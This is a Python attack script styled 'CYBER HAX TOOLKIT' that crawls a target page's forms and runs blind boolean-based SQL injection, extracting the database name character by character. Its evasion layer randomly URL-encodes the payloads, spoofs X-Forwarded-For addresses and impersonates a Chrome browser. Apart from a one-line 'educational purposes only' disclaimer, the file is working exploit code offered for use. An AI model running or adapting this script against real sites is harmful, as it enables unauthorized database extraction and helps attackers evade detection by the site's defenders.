import asyncio
import random
import string
import time
import urllib.parse
from bs4 import BeautifulSoup
from curl_cffi.requests import AsyncSession

class Colors:
    BLUE = '\033[94m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    RESET = '\033[0m'

def print_banner():
    print(f"{Colors.BLUE}================================================")
    print(f"{Colors.RED}           CYBER HAX TOOLKIT                    ")
    print(f"{Colors.GREEN}   Developer: Cyber Hax                         ")
    print(f"{Colors.YELLOW}   Rights: Cyber Hax                            ")
    print(f"{Colors.BLUE}   Protection: Protected by Cyber Hax           ")
    print(f"{Colors.RED}================================================")
    print(f"{Colors.RESET}")
    print(f"{Colors.GREEN}[!] Instructions:")
    print(f"{Colors.RESET} 1. Ensure you have the required libraries installed.")
    print(f"{Colors.RESET} 2. Usage: python3 script.py")
    print(f"{Colors.RESET} 3. This tool is for educational purposes only.")
    print(f"{Colors.BLUE}================================================\n{Colors.RESET}")

class AdvancedCyberEngine:
    def __init__(self):
        self.user_agents = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36"]
        self.alphabet = string.ascii_lowercase + string.digits
        
    def _get_random_headers(self):
        return {"User-Agent": random.choice(self.user_agents), "X-Forwarded-For": f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.1"}

    def _apply_evasion(self, payload):
        strategies = [
            lambda p: p,
            lambda p: urllib.parse.quote(p), 
            lambda p: urllib.parse.quote(urllib.parse.quote(p)), 
            lambda p: "".join([f"%{hex(ord(c))[2:]}" for c in p]), 
        ]
        return random.choice(strategies)(payload)

    async def blind_sqli_inference(self, session, url, param_name):
        print(f"[+] Starting Inference on {param_name}...")
        extracted_data = ""
        
        for i in range(1, 15): 
            for char in self.alphabet:
                payload = f"' AND (SELECT SUBSTRING(database(),{i},1))='{char}'--"
                params = {param_name: [payload, "1"]} 
                
                resp = await session.get(url, params=params, headers=self._get_random_headers())
                if "true_condition_indicator" in resp.text or len(resp.text) > 1000: 
                    extracted_data += char
                    break
        return extracted_data

    async def run(self, target_url):
        async with AsyncSession(impersonate="chrome126") as session:
            resp = await session.get(target_url)
            soup = BeautifulSoup(resp.text, 'html.parser')
            csrf = soup.find('input', {'name': 'csrf_token'})
            token = csrf.get('value') if csrf else "none"

            forms = soup.find_all('form')
            for form in forms:
                action = form.get('action')
                inputs = {i.get('name'): '1' for i in form.find_all('input') if i.get('name')}
                
                inputs['id'] = ["1' AND 1=1--", "1"] 
                
                print(f"[!] Testing form: {action} with CSRF: {token}")
                db_name = await self.blind_sqli_inference(session, target_url, 'id')
                print(f"[*] Inference Result: {db_name}")

if __name__ == "__main__":
    print_banner()
    engine = AdvancedCyberEngine()
    asyncio.run(engine.run("http://example.com"))